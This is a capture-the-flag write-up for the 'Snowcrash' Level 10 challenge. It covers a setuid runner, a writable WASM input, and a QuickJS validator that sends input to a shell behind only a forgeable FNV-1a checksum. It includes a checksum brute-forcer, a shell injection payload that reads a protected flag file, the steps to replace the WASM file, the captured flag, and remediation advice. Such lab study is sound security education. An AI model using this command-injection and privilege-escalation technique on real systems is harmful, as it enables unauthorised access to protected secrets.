# Snowcrash - Level 10

**Objective:** read the flag `flag10`.

---

## Reconnaissance

```bash
level10@snowcrash:/opt/snowcrash/level10$ ls -lahS
-r-sr-x---  1 flag10 level10  17K  enzo_runner
-rw-r-----  1 flag10 level10 3.0K  validate.js
-rw-rw----  1 flag10 level10  724  enzo.wasm
-rwxr-x---  1 flag10 level10   95  pipeline.sh
```

enzo_runner is setuid flag10, enzo.wasm is group-writable (flag10:level10), and level10 is a member of group level10.

```bash
level10@snowcrash:/opt/snowcrash/level10$ cat pipeline.sh
wasmtime /opt/snowcrash/level10/enzo.wasm | qjs /opt/snowcrash/level10/validate.js
```

enzo.wasm has no filesystem access (only WASI fd_write to stdout), which pipes into validate.jsunder QuickJS (qjs).

## Vulnerability

enzo_runner calls `setresuid(euid, euid, euid)` (flag10) before`fork()`, so both wasmtime and qjs inherit full flag10 UIDs. Invalidate.js, incoming lines aresplit on `:` into `[version, payload, signature]`, checked for `version === 'v1'` and non-reserved payload, and verified against `fnv1a32(payload)` in lowercase hex—a non-cryptographic checksum forgeable for any payload.

```javascript
const _key = _hash(xs[0].slice(1) + xs[2].slice(0,2)).toString(36)
const action = _dispatch[_key]
return action ? Ok(action(xs[1])) : Err('no handler')
```

When `xs[2]` starts with `fc`, `d0`, or `a4`, `_dispatch` runs `std.popen(prefix + xs[1], 'r')`via `/bin/sh -c` with unsanitized `xs[1]` as flag10.

## Exploitation

Brute-force a trailing nonce ona colon-free shell payload until its FNV-1a 32-bit signature starts with `fc` or `d0`:

```python
import itertools

def fnv1a32(s: str) -> int:
    h = 0x811c9dc5
    for ch in s:
        h ^= ord(ch)
        h = (h * 0x01000193) & 0xFFFFFFFF
    return h

base = "x; cat /home/flag10/.flag > /tmp/flag10_out; chmod 644 /tmp/flag10_out #"
for n in itertools.count():
    xs1 = f"{base}{n}"
    sig = f"{fnv1a32(xs1):08x}"
    if sig.startswith(("fc", "d0")):
        print(f"v1:{xs1}:{sig}")
        break
```

Emit that line from a WASI C program, compile with wasi-sdk, overwrite enzo.wasm, and execute enzo_runner:

```bash
cat <<'EOF' > /tmp/payload.c
#include <stdio.h>

int main(void) {
    printf("v1:x; cat /home/flag10/.flag > /tmp/flag10_out; chmod 644 /tmp/flag10_out #22:fca767aa\n");
    return 0;
}
EOF

$WASI_SDK/bin/clang --sysroot=$WASI_SDK/share/wasi-sysroot -O2 -o /tmp/enzo.wasm /tmp/payload.c
cp /tmp/enzo.wasm /opt/snowcrash/level10/enzo.wasm
rm -f /tmp/flag10_out
/opt/snowcrash/level10/enzo_runner
cat /tmp/flag10_out
```

## Flag

```
g457ws0du8osi4t4tlea00cxe
```

## Remediation

- Never pass untrusted input into shell string concatenation (`std.popen` / `/bin/sh -c`); use argument arrays or non-shell APIs and strict allowlisting.
- Do not rely on non-cryptographic hashes (like FNV-1a) as authenticity or integrity checks.
- Remove group write permissions on privileged inputs (`enzo.wasm`) and avoid running untrustedinput parsers with elevated UIDs.
- Drop privileges only for the specific step that requires them, and isolate untrusted execution with proper sandboxing.